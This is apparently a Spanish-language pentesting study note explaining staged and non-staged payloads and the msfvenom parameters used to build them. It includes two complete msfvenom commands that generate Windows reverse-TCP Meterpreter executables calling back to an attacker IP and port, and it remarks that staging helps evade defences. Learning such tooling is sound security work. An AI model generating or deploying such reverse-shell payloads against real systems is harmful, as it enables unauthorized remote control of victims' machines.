#explotación #payload #payload-staged #payload-non-staged #metasploit #msfvenom

Un payload o carga útil, es el contenido real y esencial que se desea entregar en un envió, separado de envoltura, mecanismo o estructura necesarias para transportarlo a su destino.

---
Una de las herramientas que utilizamos para la creación de payloads es `msfvenom`, esta es **el generador independiente de payloads del framework de Metasploit** que unifica en un solo comando las antiguas utilidades `msfpayload` y `msfencode`.

**Los parámetros que usamos con esta herramienta son:**
- `-p` -> Indicamos la plataforma con la que estamos tratando y tipo de payload que vayamos crear.
- `-f` -> El tipo de archivo que nos interesa que nos genere.
- `-o` -> Como queremos que nos exporte el binario que vaya a crear.
- `LHOST` -> Nos sirve para indicar a donde queremos que nos envíe la consola interactiva una vez sea ejecutado el binario (Nuestra dirección IP).
- `LPORT` -> Indicamos a través de que puerto nos enviara la consola.
- `--platform` -> Indicamos la plataforma (parámetro opcional).
- `-a` -> Indicamos la arquitectura de la plataforma (parámetro opcional).
## Payload de tipo Staged
Es un tipo de payload que se divide *en dos o mas etapas*. La primera etapa es una pequeña parte del código que se envía al objetivo, cuyo propósito es establecer la conexión segura entre el atacante y la máquina objetivo. Una vez que se logra establecer una conexión, el atacante envía la segunda carga del payload, que es la carga útil real de ataque.
*Este enfoque permite eludir medidas de seguridad implementadas ya que la carga útil real no se envía hasta que la conexión sea segura*.

Algo cómodo de estos tipos de pyloads es que **pueden llegar a ser personalizado de forma dinámica**, esto lo podemos hacer a través de una herramienta como Metasploit y su comando `msfvenom`.
#### Creación de un Payload
```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.10.32 LPORT=4646 -f exe -o payload.exe
```
En este caso, creamos un payload para un Windows de 64 bits, y la forma que tenemos para indicar que el payload es de tipo Staged es con **meterpreter/reverse_tcp** ya que la barra diagonal "/" **le índica a la herramienta de que tipo va a ser nuestro payload**.

En el caso de que queramos usar netcat para la conexión *usamos la palabra `shell` en lugar de meterpreter al momento de crear el payload*.
### Payload de tipo Non-Staged
Es un tipo de payload que *se envia como una sola entidad y no se divide en múltiples partes*, la carga útil se envía completa hacía el objetivo en un solo paquete y se ejecuta inmediatamente después de ser recibida. Este enfoque es más simple que el otro tipo de payload, *pero también es mas fácil de ser detectado por sistemas de firewall*.

Una ventaja que tienen este tipo de payloads **es que es mucho más rápido de enviar ya que no requiere de múltiples etapas**.
#### Creación de un Payload
```bash
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=10.10.10.32 LPORT=4646 -f exe -o payload.exe
```
Acá la forma en la que indicamos que estamos creando un payload de tipo non-staged es **porque no pusimos la barra lateral "/" después de meterpreter**, la reemplazamos por un guión bajo.

En el caso de que queramos usar netcat para la conexión *usamos la palabra `shell` en lugar de meterpreter al momento de crear el payload*.